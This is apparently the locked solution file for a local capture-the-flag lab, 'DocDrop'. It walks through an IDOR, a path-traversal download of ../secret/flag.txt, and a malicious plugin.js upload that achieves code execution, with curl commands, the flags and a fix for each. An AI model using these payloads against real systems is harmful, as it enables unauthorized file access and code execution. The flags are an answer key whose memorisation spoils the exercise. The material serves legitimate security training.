# DocDrop — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution docdrop`.

Start with `bountylab start docdrop` and open `http://127.0.0.1:18086`.
Accounts: `alice@test.local / Alice#2026`, `bob@test.local / Bob#2026`.

```powershell
'{"email":"alice@test.local","password":"Alice#2026"}' | Set-Content -Encoding ascii login.json
$alice = (curl.exe -s -X POST http://127.0.0.1:18086/api/login -H "Content-Type: application/json" --data-binary "@login.json" | ConvertFrom-Json).token
```

---

## 1. `file-metadata-idor` (high, CWE-639, 300 points)

**Root cause:** `/api/files/:id` looks up the file by id without checking
`owner`.

```powershell
curl.exe -s http://127.0.0.1:18086/api/files/1 -H "Authorization: Bearer $alice"
```

If Bob uploaded a file, its `note` contains:

```
FLAG{1d0r_f1l3_m3t4d4t4_l34ks_n0t3s}
```

**Fix:** filter by `owner === user.id` and return 404 on mismatch.

---

## 2. `download-traversal` (high, CWE-22, 400 points)

**Root cause:** `path.join(UPLOADS, name)` without confining the result.

```powershell
curl.exe -s "http://127.0.0.1:18086/api/download?name=../secret/flag.txt"
```

```
FLAG{p4th_tr4v3rs4l_0ut_0f_th3_upl04d_f0ld3r}
```

**Fix:** resolve and verify the path starts with the uploads folder
(`resolved.startsWith(UPLOADS + path.sep)`), or serve by id from a map.

---

## 3. `plugin-upload-rce` (critical, CWE-434, 500 points)

**Root cause:** uploads accept any file type and are stored by their original
name. The preview pipeline `require()`s every `.js` file in `plugins/`.

1. Upload a malicious plugin (the upload folder is the same one the pipeline
   scans in this lab build):

```powershell
@'
const fs = require('fs');
fs.writeFileSync('/app/uploads/pwned.txt', fs.readFileSync('/app/secret/preview-flag.txt'));
'@ | Set-Content -Encoding ascii plugin.js
curl.exe -s -X POST http://127.0.0.1:18086/api/files -H "Authorization: Bearer $alice" -F "file=@plugin.js"
```

2. Trigger the pipeline:

```powershell
curl.exe -s -X POST http://127.0.0.1:18086/api/preview/run
```

3. Read what the plugin wrote:

```powershell
curl.exe -s http://127.0.0.1:18086/uploads/pwned.txt
```

```
FLAG{unr3str1ct3d_upl04d_runs_c0d3}
```

**Fix:** allow-list file types and re-encode images, store uploads outside
the executable tree with generated names, never `require()` user content,
and run the pipeline as an unprivileged process with a read-only filesystem.

---

## Flags

Submit each with `bountylab submit docdrop <flag>`.
